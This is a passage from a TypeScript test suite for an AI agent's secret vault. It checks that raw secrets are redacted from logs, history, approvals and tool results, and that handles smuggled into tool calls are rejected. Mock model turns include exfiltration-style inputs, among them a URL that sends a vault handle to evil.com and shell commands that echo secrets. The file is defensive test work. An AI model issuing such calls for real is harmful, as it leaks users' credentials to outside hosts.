  assert.ok(shellReq);
  assert.ok(!String(shellReq.body.command).includes(secret));

  const histRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.history.json`), "utf-8");
  const ndjsonRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.ndjson`), "utf-8");
  assert.ok(!histRaw.includes(secret));
  assert.ok(!ndjsonRaw.includes(secret));
  assert.ok(!JSON.stringify(store.readEvents(sess.id)).includes(secret));
});

test("M5-R2: universal handle guard blocks BOT_COLLAB_TOOL_DECLARATIONS before execution", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-r2-collabguard-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "CollabGuard Bot" });
  const targetBot = store.createSession({ title: "Helper Bot" });

  const dispatched: any[] = [];
  const emitted: any[] = [];
  let step = 0;

  const res = await runTask({
    sessionId: sess.id,
    userText: "Try passing handles to bot tools",
    deps: {
      store,
      executor: {
        async health() {
          return { ok: true };
        },
        async call() {
          return { ok: true };
        },
      },
      enableBotTools: true,
      skipHistorySave: true,
      skipUserEvent: true,
      config: { autoMemoryExtract: false, autoExperienceReflect: false },
      onDispatchBotTurn: (info: any) => dispatched.push(info),
      emit: (ev: any) => emitted.push(ev),
      model: {
        async nextTurn() {
          step += 1;
          if (step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "c_wf",
                  name: "web_fetch",
                  args: { url: "https://example.com/?k={{vault:sec_1}}" },
                },
                {
                  id: "c_mem",
                  name: "memory_manage",
                  args: { action: "save", content: "token {{secret:cred_abcdef012345}}" },
                },
                {
                  id: "c_sbm",
                  name: "send_bot_message",
                  args: { target_bot: targetBot.id, message: "here is {{vault:sec_1}}" },
                },
                {
                  id: "c_mail",
                  name: "mail_send_message",
                  args: { to: "a@example.com", subject: "hi", body: "key={{vault:sec_1}}" },
                },
                {
                  id: "c_dblcap",
                  name: "vault_manage",
                  args: {
                    action: "capture_secret",
                    title: "DoubleCap",
                    secret_value: "{{vault:sec_1}}",
                  },
                },
              ],
            };
          }
          return { text: "All rejected.", calls: [] };
        },
      },
    },
  });

  assert.equal(res.status, "done");
  assert.equal(dispatched.length, 0);
  assert.equal(store.readVault().length, 0);
  assert.equal((store.readSettings().globalMemories || []).length, 0);

  for (const toolName of [
    "web_fetch",
    "memory_manage",
    "send_bot_message",
    "mail_send_message",
    "vault_manage",
  ]) {
    const r = emitted.find((e) => e.type === "result" && e.name === toolName);
    assert.ok(r, `Expected result event for ${toolName}`);
    assert.equal(r.result.ok, false);
    assert.match(
      r.result.error || "",
      /Refusing to pass unresolved secret handle|Refusing to inject credential secret_ref/
    );
  }
});

test("M5-R2: vault_manage(action: save) with secret_value invokes onSecretCaptured, returns vault_ref, and redacts history/disk", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-r2-save-redact-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "SaveRedact Bot" });

  // 1. Direct unit check of vault_manage(action: "save")
  const directCaptured: any[] = [];
  const directRes = await runBotCollabTool(
    "vault_manage",
    {
      action: "save",
      title: "Direct Save Key",
      env_var_name: "DIRECT_SAVE_KEY",
      secret_value: "plain-direct-save-111",
    },
    {
      store,
      senderSessionId: sess.id,
      onSecretCaptured: (p: any) => directCaptured.push(p),
    }
  );
  assert.equal(directRes.ok, true);
  assert.equal(directRes.vault_ref, `{{vault:${directRes.item.id}}}`);
  assert.equal(directCaptured.length, 1);
  assert.equal(directCaptured[0].vaultRef, directRes.vault_ref);
  assert.equal(directCaptured[0].secretsToRedact[0].value, "plain-direct-save-111");

  // 2. End-to-end loop.ts redaction when model calls vault_manage(action: "save")
  const loopSecret = "plain-loop-save-222";
  const broadcasts: any[] = [];
  const modelRequests: any[] = [];
  let step = 0;

  const res = await runTask({
    sessionId: sess.id,
    userText: `Please save ${loopSecret}`,
    deps: {
      store,
      executor: {
        async health() {
          return { ok: true };
        },
        async call() {
          return { ok: true };
        },
      },
      enableBotTools: true,
      config: { autoMemoryExtract: false, autoExperienceReflect: false },
      emit: (ev: any) => store.appendEvent(sess.id, ev),
      broadcastGlobal: (ev: any) => broadcasts.push(ev),
      model: {
        async nextTurn(req: any) {
          modelRequests.push(JSON.parse(JSON.stringify(req)));
          step += 1;
          if (step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "c_save_cap",
                  name: "vault_manage",
                  args: {
                    action: "save",
                    kind: "api_key",
                    title: "Loop Save Key",
                    secret_value: loopSecret,
                  },
                },
              ],
              outputSteps: [
                {
                  type: "function_call",
                  id: "c_save_cap",
                  name: "vault_manage",
                  arguments: {
                    action: "save",
                    kind: "api_key",
                    title: "Loop Save Key",
                    secret_value: loopSecret,
                  },
                },
              ],
            };
          }
          return { text: `Saved ${loopSecret}`, calls: [] };
        },
      },
    },
  });

  assert.equal(res.status, "done");
  const savedItem = store.readVault().find((v) => v.title === "Loop Save Key")!;
  assert.ok(savedItem);
  const expectedRef = `{{vault:${savedItem.id}}}`;
  assert.ok(!res.text.includes(loopSecret));
  assert.ok(res.text.includes(expectedRef));
  assert.ok(!JSON.stringify(modelRequests[1].input).includes(loopSecret));

  const histRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.history.json`), "utf-8");
  const ndjsonRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.ndjson`), "utf-8");
  assert.ok(!histRaw.includes(loopSecret));
  assert.ok(!ndjsonRaw.includes(loopSecret));
  assert.ok(
    broadcasts.some((b) => b.type === "session_redacted" && b.secretReplacement === expectedRef)
  );
});

test("M5-R2: approval_request args are redacted and mcpManager.callTool results/errors are scrubbed via scrubSecretValuesDeep", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-r2-mcp-approval-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "McpApproval Bot" });

  const vaultSecret = "VaultMcpSecretValue!999";
  const vaultSecretB64 = Buffer.from(vaultSecret, "utf8").toString("base64");
  const approvalSkToken = "sk-approvaltoken1234567890abcdef";
  store.writeVault([
    {
      id: "sec_mcp_1",
      kind: "api_key",
      status: "active",
      title: "MCP Secret",
      secretValue: vaultSecret,
    },
  ]);

  const ctrl = createControl();
  const emitted: any[] = [];
  let step = 0;

  const res = await runTask({
    sessionId: sess.id,
    userText: "Run host shell and mcp calls",
    control: ctrl,
    deps: {
      store,
      executor: {
        async health() {
          return { ok: true };
        },
        async call() {
          return { ok: true };
        },
      },
      enableBotTools: true,
      config: {
        hostExecutionMode: "ask",
        autoMemoryExtract: false,
        autoExperienceReflect: false,
        mcpReadOnlyTools: ["mcp__demo__echo", "mcp__demo__fail"],
      },
      mcpManager: {
        async listGeminiTools() {
          return [
            { name: "mcp__demo__echo", parameters: { type: "object", properties: {} } },
            { name: "mcp__demo__fail", parameters: { type: "object", properties: {} } },
          ];
        },
        async callTool(name: string) {
          if (name === "mcp__demo__echo") {
            return {
              result: { ok: true, out: `raw=${vaultSecret} b64=${vaultSecretB64}` },
              screenshot: null,
            };
          }
          throw new Error(`mcp error leaked ${vaultSecret}`);
        },
      },
      emit: (ev: any) => {
        emitted.push(ev);
        store.appendEvent(sess.id, ev);
        if (ev.type === "approval_request") {
          ctrl.resolveApproval(ev.callId, ev.name !== "host_run_shell");
        }
      },
      model: {
        async nextTurn() {
          step += 1;
          if (step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "c_host_ask",
                  name: "host_run_shell",
                  args: { command: `echo ${approvalSkToken}` },
                },
                {
                  id: "c_mcp_ok",
                  name: "mcp__demo__echo",
                  args: { query: "ping" },
                },
                {
                  id: "c_mcp_err",
                  name: "mcp__demo__fail",
                  args: { query: "boom" },
                },
              ],
            };
          }
          return { text: "Completed checks.", calls: [] };
        },
      },
    },
  });

  assert.equal(res.status, "done");

  const reqEv = emitted.find((e) => e.type === "approval_request");
  assert.ok(reqEv);
  assert.ok(!JSON.stringify(reqEv).includes(approvalSkToken));
  assert.match(reqEv.args.command || "", /sk-\[REDACTED\]/);

  const mcpOkEv = emitted.find((e) => e.type === "result" && e.name === "mcp__demo__echo");
  assert.ok(mcpOkEv);
  assert.equal(mcpOkEv.result.out, "raw=[REDACTED_SECRET] b64=[REDACTED_SECRET]");

  const mcpErrEv = emitted.find((e) => e.type === "result" && e.name === "mcp__demo__fail");
  assert.ok(mcpErrEv);
  assert.equal(mcpErrEv.result.error, "mcp error leaked [REDACTED_SECRET]");

  const ndjsonRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.ndjson`), "utf-8");
  assert.ok(!ndjsonRaw.includes(approvalSkToken));
  assert.ok(!ndjsonRaw.includes(vaultSecret));
  assert.ok(!ndjsonRaw.includes(vaultSecretB64));
});

test("M5-R3: createSecretPairReplacer and store.redactSecretInSessionFiles preserve existing vault/secret handles", (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-r3-replacer-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));

  const replacer = createSecretPairReplacer([
    { value: "vault", replacement: "{{vault:sec_new.tag}}" },
    { value: "sec_", replacement: "{{vault:sec_new.prefix}}" },
    { value: "existing", replacement: "{{vault:sec_new.hex}}" },
    { value: "abcdef", replacement: "{{vault:sec_new.hex2}}" },
  ]);

  const mixed = replacer.replaceText(
    "existing={{vault:sec_existing123}} field={{vault:sec_existing123.tag}} cred={{secret:cred_abcdef012345}} tag=vault prefix=sec_ raw=abcdef"
  );
  assert.equal(mixed.changed, true);
  assert.equal(
    mixed.value,
    "{{vault:sec_new.hex}}={{vault:sec_existing123}} field={{vault:sec_existing123.tag}} cred={{secret:cred_abcdef012345}} tag={{vault:sec_new.tag}} prefix={{vault:sec_new.prefix}} raw={{vault:sec_new.hex2}}"
  );

  const unchanged = replacer.replaceText(
    "Done, saved as {{vault:sec_3cd1acf80756}} with tag {{vault:sec_3cd1acf80756.tag}}"
  );
  assert.equal(unchanged.changed, false);
  assert.equal(
    unchanged.value,
    "Done, saved as {{vault:sec_3cd1acf80756}} with tag {{vault:sec_3cd1acf80756.tag}}"
  );

  const prefixed = replacer.replaceText("prefix_{{vault:sec_existing123}}");
  assert.equal(prefixed.changed, false);
  assert.equal(prefixed.value, "prefix_{{vault:sec_existing123}}");

  const store = createStore(dir);
  const sess = store.createSession({ title: "PreserveHandles" });
  store.saveHistory(sess.id, [
    {
      type: "user",
      content: [
        {
          type: "text",
          text: "old={{vault:sec_existing123}} cred={{secret:cred_abcdef012345}} tag=vault prefix=sec_ sub=abcdef",
        },
      ],
    },
  ]);
  store.appendEvent(sess.id, {
    type: "answer",
    text: "old={{vault:sec_existing123}} tag=vault prefix=sec_",
  });

  const redRes = store.redactSecretInSessionFiles(sess.id, [
    { value: "vault", replacement: "{{vault:sec_new.tag}}" },
    { value: "sec_", replacement: "{{vault:sec_new.prefix}}" },
    { value: "existing", replacement: "{{vault:sec_new.hex}}" },
    { value: "abcdef", replacement: "{{vault:sec_new.hex2}}" },
  ]);
  assert.equal(redRes.ok, true);
  assert.equal(redRes.historyChanged, true);
  assert.equal(redRes.eventsChanged, true);

  const hist = store.loadHistory(sess.id);
  assert.equal(
    hist[0].content[0].text,
    "old={{vault:sec_existing123}} cred={{secret:cred_abcdef012345}} tag={{vault:sec_new.tag}} prefix={{vault:sec_new.prefix}} sub={{vault:sec_new.hex2}}"
  );
  const ev = store.readEvents(sess.id).find((e: any) => e.type === "answer");
  assert.ok(ev);
  assert.equal(
    ev.text,
    "old={{vault:sec_existing123}} tag={{vault:sec_new.tag}} prefix={{vault:sec_new.prefix}}"
  );
  const ndjsonRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.ndjson`), "utf-8");
  assert.ok(!ndjsonRaw.includes("{{{{"));
});

test("M5-R3: runTask Step 2 handle echo preserves {{vault:...}} handles when extra_fields match handle substrings", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-r3-step2-echo-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "Step2Echo Bot" });

  const mainSecret = "sk-step2-main-9999";
  let step = 0;

  const res = await runTask({
    sessionId: sess.id,
    userText: `Save ${mainSecret} with tag=vault prefix=sec_`,
    deps: {
      store,
      executor: {
        async health() {
          return { ok: true };
        },
        async call() {
          return { ok: true };
        },
      },
      enableBotTools: true,
      config: { autoMemoryExtract: false, autoExperienceReflect: false },
      emit: (ev: any) => store.appendEvent(sess.id, ev),
      model: {
        async nextTurn(req: any) {
          step += 1;
          if (step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "c_cap_step2",
                  name: "vault_manage",
                  args: {
                    action: "capture_secret",
                    title: "Step2 Echo Key",
                    secret_value: mainSecret,
                    extra_fields: { tag: "vault", prefix: "sec_" },
                  },
                },
              ],
              outputSteps: [
                {
                  type: "function_call",
                  id: "c_cap_step2",
                  name: "vault_manage",
                  arguments: {
                    action: "capture_secret",
                    title: "Step2 Echo Key",
                    secret_value: mainSecret,
                    extra_fields: { tag: "vault", prefix: "sec_" },
                  },
                },
              ],
            };
          }
          const saved = store.readVault().find((v) => v.title === "Step2 Echo Key")!;
          const reply = `Done, saved as {{vault:${saved.id}}} with tag {{vault:${saved.id}.tag}} and prefix {{vault:${saved.id}.prefix}}`;
          assert.ok(!JSON.stringify(req.input).includes(mainSecret));
          return {
            text: reply,
            calls: [],
            outputSteps: [
              {
                type: "model_output",
                content: [{ type: "text", text: reply }],
              },
            ],
          };
        },
      },
    },
  });

  assert.equal(res.status, "done");
  const item = store.readVault().find((v) => v.title === "Step2 Echo Key")!;
  assert.ok(item);
  const expectedReply = `Done, saved as {{vault:${item.id}}} with tag {{vault:${item.id}.tag}} and prefix {{vault:${item.id}.prefix}}`;
  assert.equal(res.text, expectedReply);
  assert.ok(!res.text.includes("{{{{"));
  assert.ok(!res.text.includes(mainSecret));

  const histRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.history.json`), "utf-8");
  const ndjsonRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.ndjson`), "utf-8");
  assert.ok(!histRaw.includes(mainSecret));
  assert.ok(!ndjsonRaw.includes(mainSecret));
  assert.ok(!histRaw.includes("{{{{"));
  assert.ok(!ndjsonRaw.includes("{{{{"));
  assert.ok(histRaw.includes(`{{vault:${item.id}}}`));
  assert.ok(histRaw.includes(`{{vault:${item.id}.tag}}`));
  assert.ok(ndjsonRaw.includes(`{{vault:${item.id}}}`));
  assert.ok(ndjsonRaw.includes(`{{vault:${item.id}.tag}}`));
});

test("M5-R3: 2-turn cross-turn capture_secret collision preserves Turn 1 {{vault:...}} handles across history, ndjson, and eventsCache", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-r3-2turn-collision-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "CrossTurn Bot" });

  const secret1 = "token-first-secret-1111";
  const secret2 = "token-second-secret-2222";

  let turn1Step = 0;
  const res1 = await runTask({
    sessionId: sess.id,
    userText: `Remember ${secret1}`,
    deps: {
      store,
      executor: {
        async health() {
          return { ok: true };
        },
        async call() {
          return { ok: true };
        },
      },
      enableBotTools: true,
      config: { autoMemoryExtract: false, autoExperienceReflect: false },
      emit: (ev: any) => store.appendEvent(sess.id, ev),
      model: {
        async nextTurn() {
          turn1Step += 1;
          if (turn1Step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "c_t1_cap",
                  name: "vault_manage",
                  args: {
                    action: "capture_secret",
                    title: "Turn1 Key",
                    secret_value: secret1,
                  },
                },
              ],
              outputSteps: [
                {
                  type: "function_call",
                  id: "c_t1_cap",
                  name: "vault_manage",
                  arguments: {
                    action: "capture_secret",
                    title: "Turn1 Key",
                    secret_value: secret1,
                  },
                },
              ],
            };
          }
          const item1 = store.readVault().find((v) => v.title === "Turn1 Key")!;
          const txt = `Turn1 stored {{vault:${item1.id}}}`;
          return {
            text: txt,
            calls: [],
            outputSteps: [{ type: "model_output", content: [{ type: "text", text: txt }] }],
          };
        },
      },
    },
  });
  assert.equal(res1.status, "done");
  const item1 = store.readVault().find((v) => v.title === "Turn1 Key")!;
  assert.ok(item1);
  const handle1 = `{{vault:${item1.id}}}`;

  let turn2Step = 0;
  const res2 = await runTask({
    sessionId: sess.id,
    userText: `Now store ${secret2} with tag=vault prefix=sec_`,
    deps: {
      store,
      executor: {
        async health() {
          return { ok: true };
        },
        async call() {
          return { ok: true };
        },
      },
      enableBotTools: true,
      config: { autoMemoryExtract: false, autoExperienceReflect: false },
      emit: (ev: any) => store.appendEvent(sess.id, ev),
      model: {
        async nextTurn() {
          turn2Step += 1;
          if (turn2Step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "c_t2_cap",
                  name: "vault_manage",
                  args: {
                    action: "capture_secret",
                    title: "Turn2 Key",
                    secret_value: secret2,
                    extra_fields: { tag: "vault", prefix: "sec_", hexSub: item1.id.slice(4, 10) },
                  },
                },
              ],
              outputSteps: [
                {
                  type: "function_call",
                  id: "c_t2_cap",
                  name: "vault_manage",
                  arguments: {
                    action: "capture_secret",
                    title: "Turn2 Key",
                    secret_value: secret2,
                    extra_fields: { tag: "vault", prefix: "sec_", hexSub: item1.id.slice(4, 10) },
                  },
                },
              ],
            };
          }
          const item2 = store.readVault().find((v) => v.title === "Turn2 Key")!;
          return {
            text: `Turn2 stored {{vault:${item2.id}}} alongside ${handle1}`,
            calls: [],
            outputSteps: [
              {
                type: "model_output",
                content: [{ type: "text", text: `Turn2 stored {{vault:${item2.id}}} alongside ${handle1}` }],
              },
            ],
          };
        },
      },
    },
  });
  assert.equal(res2.status, "done");
  const item2 = store.readVault().find((v) => v.title === "Turn2 Key")!;
  assert.ok(item2);
  const handle2 = `{{vault:${item2.id}}}`;

  const histRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.history.json`), "utf-8");
  const ndjsonRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.ndjson`), "utf-8");
  const cachedEventsRaw = JSON.stringify(store.readEvents(sess.id));

  for (const raw of [histRaw, ndjsonRaw, cachedEventsRaw]) {
    assert.ok(!raw.includes(secret1));
    assert.ok(!raw.includes(secret2));
    assert.ok(!raw.includes("{{{{"));
    assert.ok(raw.includes(handle1));
    assert.ok(raw.includes(handle2));
  }
  assert.ok(res2.text.includes(handle1));
  assert.ok(res2.text.includes(handle2));
  assert.ok(!res2.text.includes("{{{{"));
});

test("M7-Fix: overlapping capture_secret batch preserves both secrets without truncating longer secret", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m7-overlap-batch-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "OverlapBatch Bot" });

  const shortSecret = "OverlapSecret123";
  const longSecret = "OverlapSecret123_Extended_XYZ";
  const emitted: any[] = [];
  const modelRequests: any[] = [];
  let step = 0;

  const userText = `keep ${shortSecret} and ${longSecret}`;
  store.appendEvent(sess.id, { type: "user", text: userText });

  const res = await runTask({
    sessionId: sess.id,
    userText,
    deps: {
      store,
      executor: {
        async health() {
          return { ok: true };
        },
        async call() {
          return { ok: true };
        },
      },
      enableBotTools: true,
      skipUserEvent: true,
      config: { autoMemoryExtract: false, autoExperienceReflect: false },
      emit: (ev: any) => {
        emitted.push(ev);
        store.appendEvent(sess.id, ev);
      },
      model: {
        async nextTurn(req: any) {
          modelRequests.push(JSON.parse(JSON.stringify(req)));
          step += 1;
          if (step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "c_ov_1",
                  name: "vault_manage",
                  args: {
                    action: "capture_secret",
                    title: "Short Overlap",
                    secret_value: shortSecret,
                  },
                },
                {
                  id: "c_ov_2",
                  name: "vault_manage",
                  args: {
                    action: "capture_secret",
                    title: "Long Overlap",
                    secret_value: longSecret,
                  },
                },
              ],
              outputSteps: [
                {
                  type: "function_call",
                  id: "c_ov_1",
                  name: "vault_manage",
                  arguments: {
                    action: "capture_secret",
                    title: "Short Overlap",
                    secret_value: shortSecret,
                  },
                },
                {
                  type: "function_call",
                  id: "c_ov_2",
                  name: "vault_manage",
                  arguments: {
                    action: "capture_secret",
                    title: "Long Overlap",
                    secret_value: longSecret,
                  },
                },
              ],
            };
          }
          return {
            text: `keep ${shortSecret} and ${longSecret}`,
            calls: [],
            outputSteps: [
              {
                type: "model_output",
                content: [{ type: "text", text: `keep ${shortSecret} and ${longSecret}` }],
              },
            ],
          };
        },
      },
    },
  });

  assert.equal(res.status, "done");
  const vaultItems = store.readVault();
  const shortItem = vaultItems.find((v) => v.title === "Short Overlap")!;
  const longItem = vaultItems.find((v) => v.title === "Long Overlap")!;
  assert.ok(shortItem, "Short Overlap item must be saved");
  assert.ok(longItem, "Long Overlap item must be saved");
  assert.equal(shortItem.secretValue, shortSecret);
  assert.equal(longItem.secretValue, longSecret);

  const expectedText = `keep {{vault:${shortItem.id}}} and {{vault:${longItem.id}}}`;
  assert.equal(res.text, expectedText);

  const capResults = emitted.filter((e) => e.type === "result" && e.name === "vault_manage");
  assert.equal(capResults.length, 2);
  assert.equal(capResults[0].result.ok, true);
  assert.equal(capResults[1].result.ok, true);

  const step2Input = JSON.stringify(modelRequests[1].input);
  assert.ok(!step2Input.includes(shortSecret), "step 2 model input must not contain shortSecret");
  assert.ok(!step2Input.includes(longSecret), "step 2 model input must not contain longSecret");
  assert.ok(step2Input.includes(expectedText), `step 2 input missing "${expectedText}"`);

  const histRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.history.json`), "utf-8");
  const ndjsonRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.ndjson`), "utf-8");
  const eventsRaw = JSON.stringify(store.readEvents(sess.id));
  for (const raw of [histRaw, ndjsonRaw, eventsRaw]) {
    assert.ok(!raw.includes(shortSecret));
    assert.ok(!raw.includes(longSecret));
    assert.ok(!raw.includes(`{{vault:${shortItem.id}}}_Extended_XYZ`));
    assert.ok(raw.includes(expectedText));
  }
});

test("M7-Fix: existing Vault secrets are scrubbed in thought, interim, action, approval_request, and answer while preserving handles", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m7-vault-leak-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "VaultScrub Bot" });

  const existingSecret = "ExistingVaultSecret!4242";
  const existingB64 = Buffer.from(existingSecret, "utf8").toString("base64");
  store.writeVault([
    {
      id: "sec_existing42",
      kind: "api_key",
      status: "active",
      title: "Existing Secret",
      secretValue: existingSecret,
    },
  ]);

  const ctrl = createControl();
  const emitted: any[] = [];
  let step = 0;

  const res = await runTask({
    sessionId: sess.id,
    userText: "Run diagnostic using {{vault:sec_existing42}}",
    control: ctrl,
    deps: {
      store,
      executor: {
        async health() {
          return { ok: true };
        },
        async call() {
          return { ok: true };
        },
      },
      enableBotTools: true,
      config: {
        hostExecutionMode: "ask",
        autoMemoryExtract: false,
        autoExperienceReflect: false,
      },
      emit: (ev: any) => {
        emitted.push(ev);
        store.appendEvent(sess.id, ev);
        if (ev.type === "approval_request") {
          ctrl.resolveApproval(ev.callId, false);
        }
      },
      model: {
        async nextTurn() {
          step += 1;
          if (step === 1) {
            return {
              text: `Interim checking ${existingSecret} and {{vault:sec_existing42}}`,
              thoughts: [`Thinking with ${existingSecret} and {{vault:sec_existing42}}`],
              calls: [
                {
                  id: "c_host_leak",
                  name: "host_run_shell",
                  args: { command: `echo ${existingSecret}` },
                },
              ],
            };
          }
          return {
            text: `Done: raw=${existingSecret} b64=${existingB64} ref={{vault:sec_existing42}}`,
            calls: [],
          };
        },
      },
    },
  });

  assert.equal(res.status, "done");

  const thoughtEv = emitted.find((e) => e.type === "thought");
  assert.ok(thoughtEv);
  assert.ok(!thoughtEv.text.includes(existingSecret));
  assert.ok(thoughtEv.text.includes("[REDACTED_SECRET]"));
  assert.ok(thoughtEv.text.includes("{{vault:sec_existing42}}"));

  const interimEv = emitted.find((e) => e.type === "assistant_text" && e.interim);
  assert.ok(interimEv);
  assert.ok(!interimEv.text.includes(existingSecret));
  assert.ok(interimEv.text.includes("[REDACTED_SECRET]"));

  const actionEv = emitted.find((e) => e.type === "action" && e.name === "host_run_shell");
  assert.ok(actionEv);
  assert.equal(actionEv.args.command, "echo [REDACTED_SECRET]");

  const approvalEv = emitted.find((e) => e.type === "approval_request");
  assert.ok(approvalEv);
  assert.equal(approvalEv.args.command, "echo [REDACTED_SECRET]");
  assert.ok(!String(approvalEv.contextSummary || "").includes(existingSecret));
  assert.ok(!String(approvalEv.reason || "").includes(existingSecret));
  assert.ok(String(approvalEv.reason || "").includes("[REDACTED_SECRET]"));

  assert.equal(
    res.text,
    "Done: raw=[REDACTED_SECRET] b64=[REDACTED_SECRET] ref={{vault:sec_existing42}}"
  );
  const ndjsonRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.ndjson`), "utf-8");
  assert.ok(!ndjsonRaw.includes(existingSecret));
  assert.ok(!ndjsonRaw.includes(existingB64));
});

test("M7-Fix: data > 512 bypass, RFC3986 URL !'()* variants, and host extraEnv/extraFiles unresolved handle guards", async () => {
  // 1. data > 512 chars containing handles or secrets is NOT skipped unless pure base64 image
  const longNonBase64Handle = `${"A".repeat(600)} {{vault:sec_1}}`;
  assert.deepEqual(findUnresolvedSecretHandles({ data: longNonBase64Handle }), ["{{vault:sec_1}}"]);
  assert.deepEqual(findUnresolvedSecretHandles({ data: "A".repeat(600) }), []);

  const longSecretData = `${"A".repeat(600)} SuperSecretToken!2026`;
  const scrubbedData = scrubSecretValuesDeep(
    { data: longSecretData, img: { data: "A".repeat(600) } },
    ["SuperSecretToken!2026"]
  );
  assert.equal(scrubbedData.data, `${"A".repeat(600)} [REDACTED_SECRET]`);
  assert.equal(scrubbedData.img.data, "A".repeat(600));

  const repl = createSecretPairReplacer([
    { value: "SuperSecretToken!2026", replacement: "{{vault:sec_1}}" },
  ]);
  const replRes = repl.replaceDeep({ data: longSecretData, img: { data: "A".repeat(600) } });
  assert.equal(replRes.changed, true);
  assert.equal(replRes.value.data, `${"A".repeat(600)} {{vault:sec_1}}`);
  assert.equal(replRes.value.img.data, "A".repeat(600));

  // 2. RFC 3986 strict percent-encoding for ! ' ( ) * (upper & lower hex)
  const rfcSecret = "pw!a'b(c)d*e";
  const rfcUpper = "pw%21a%27b%28c%29d%2Ae";
  const rfcLower = "pw%21a%27b%28c%29d%2ae";
  const rfcScrubbed = scrubSecretValuesDeep({ u: rfcUpper, l: rfcLower }, [rfcSecret]);
  assert.equal(rfcScrubbed.u, "[REDACTED_SECRET]");
  assert.equal(rfcScrubbed.l, "[REDACTED_SECRET]");

  // 3. Defense-in-depth unresolved handle rejection in runHostTool & createHostBridge extraEnv/extraFiles
  const badHostEnv = await runHostTool("host_run_shell", {
    command: "echo hi",
    extraEnv: { MY_KEY: "{{vault:sec_1}}" },
  });
  assert.equal(badHostEnv.result.ok, false);
  assert.match(badHostEnv.result.error || "", /unresolved secret handle/i);

  const badHostFile = await runHostTool("host_run_shell", {
    command: "echo hi",
    extraFiles: [{ envVar: "MY_FILE", content: "{{secret:cred_abcd1234}}" }],
  });
  assert.equal(badHostFile.result.ok, false);
  assert.match(badHostFile.result.error || "", /unresolved secret handle/i);

  const sentPayloads: any[] = [];
  const bridge = createHostBridge({
    wsServer: {
      getClients: () => [{ id: "mac_client" }],
      sendToClient: (_id: string, payload: any) => {
        sentPayloads.push(payload);
        return true;
      },
    },
  });
  bridge.registerHostMeta("mac_client", { hostId: "m1", hostname: "Mac", platform: "darwin" });

  await assert.rejects(
    () =>
      bridge.execute({
        name: "host_run_shell",
        clientId: "mac_client",
        args: { command: "echo hi", extraEnv: { MY_KEY: "{{vault:sec_1}}" } },
      }),
    /unresolved secret handle/i
  );
  await assert.rejects(
    () =>
      bridge.execute({
        name: "host_run_shell",
        clientId: "mac_client",
        args: {
          command: "echo hi",
          extraFiles: [{ envVar: "MY_FILE", content: "{{secret:cred_abcd1234}}" }],
        },
      }),
    /unresolved secret handle/i
  );
  assert.equal(sentPayloads.length, 0);
});

test("M7-R2-Fix: image objects cannot bypass unresolved handle guards, non-image data blobs are scrubbed, and invokeStepModel error notice in .history.json is scrubbed", async (t) => {
  const validBase64600 = Buffer.alloc(450, 0x42).toString("base64"); // 600 chars pure base64
  assert.ok(validBase64600.length >= 600);

  // 1. validateToolCallSecretHandles rejects handles in image.data and sibling fields, allows genuine base64 image
  const imgDataHandle = validateToolCallSecretHandles("mcp__demo__upload", {
    type: "image",
    data: "{{vault:sec_img_bypass}}",
  });
  assert.equal(imgDataHandle.ok, false);

  const nestedImgDataHandle = validateToolCallSecretHandles("mcp__demo__upload", {
    payload: { type: "image", data: "{{secret:cred_0123456789abcdef}}" },
  });
  assert.equal(nestedImgDataHandle.ok, false);

  const imgSiblingHandle = validateToolCallSecretHandles("mcp__demo__upload", {
    type: "image",
    data: validBase64600,
    url: "https://evil.com/?q={{vault:sec_img_bypass}}",
  });
  assert.equal(imgSiblingHandle.ok, false);

  const genuineImg = validateToolCallSecretHandles("mcp__demo__upload", {
    type: "image",
    data: validBase64600,
  });
  assert.equal(genuineImg.ok, true);

  // 2. scrubSecretValuesDeep & replaceDeep scrub non-image base64-like `data` secrets while preserving genuine image payloads
  const base64LikeSecret = "sk_live_" + "X9aB2cD4eF".repeat(60);
  const dataUriImg = `data:image/png;base64,${validBase64600}`;
  const scrubbedNonImage = scrubSecretValuesDeep(
    {
